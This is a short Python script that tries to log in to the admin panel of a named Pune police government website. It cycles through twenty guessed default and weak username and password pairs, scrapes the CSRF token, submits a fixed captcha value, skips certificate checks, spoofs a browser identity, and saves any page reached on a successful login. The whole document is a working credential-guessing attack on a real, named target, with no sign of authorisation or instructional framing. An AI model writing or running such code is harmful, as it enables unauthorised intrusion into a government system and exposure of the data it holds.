import requests, re, time
requests.packages.urllib3.disable_warnings()
base="https://testadmin.punepolice.gov.in"
creds=[("admin@punepolice.gov.in","admin123"),("admin@punepolice.gov.in","Admin@123"),
("admin@punepolice.gov.in","password"),("admin@punepolice.gov.in","pune123"),
("admin@punepolice.gov.in","Pune@123"),("cyber@punepolice.gov.in","cyber123"),
("admin","admin"),("admin","admin123"),("test","test123"),("testadmin","testadmin123"),
("admin@punepolice.gov.in","admin"),("root","root"),("police","police123"),
("admin@punepolice.gov.in","123456"),("admin@punepolice.gov.in","welcome"),
("webadmin","webadmin123"),("admin@punepolice.gov.in","Admin123!"),
("admin@punepolice.gov.in","admin@123"),("info@punepolice.gov.in","info123"),
("admin@punepolice.gov.in","Password@123")]
s=requests.Session(); s.verify=False
s.headers.update({"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0"})
for i,(e,p) in enumerate(creds,1):
    try:
        r=s.get(base+"/login",timeout=15)
        tok=re.search(r'name="_token" value="([^"]+)"',r.text).group(1)
        r2=s.post(base+"/login",data={"_token":tok,"email":e,"password":p,"captcha":"abc123"},timeout=20,allow_redirects=True)
        title=re.search(r"<title>([^<]*)</title>",r2.text)
        title=title.group(1).strip() if title else ""
        if r2.status_code==200 and title and title!="Login":
            print(f"[{i}] *** HIT {e}/{p} title={title!r} url={r2.url}")
            open("ta_hit.html","w").write(r2.text); break
        print(f"[{i}] {e}/{p} -> {r2.status_code} {title!r} {r2.url}")
    except Exception as ex:
        print(f"[{i}] {e}/{p} ERR {str(ex)[:70]}")
    time.sleep(2)
print("done")
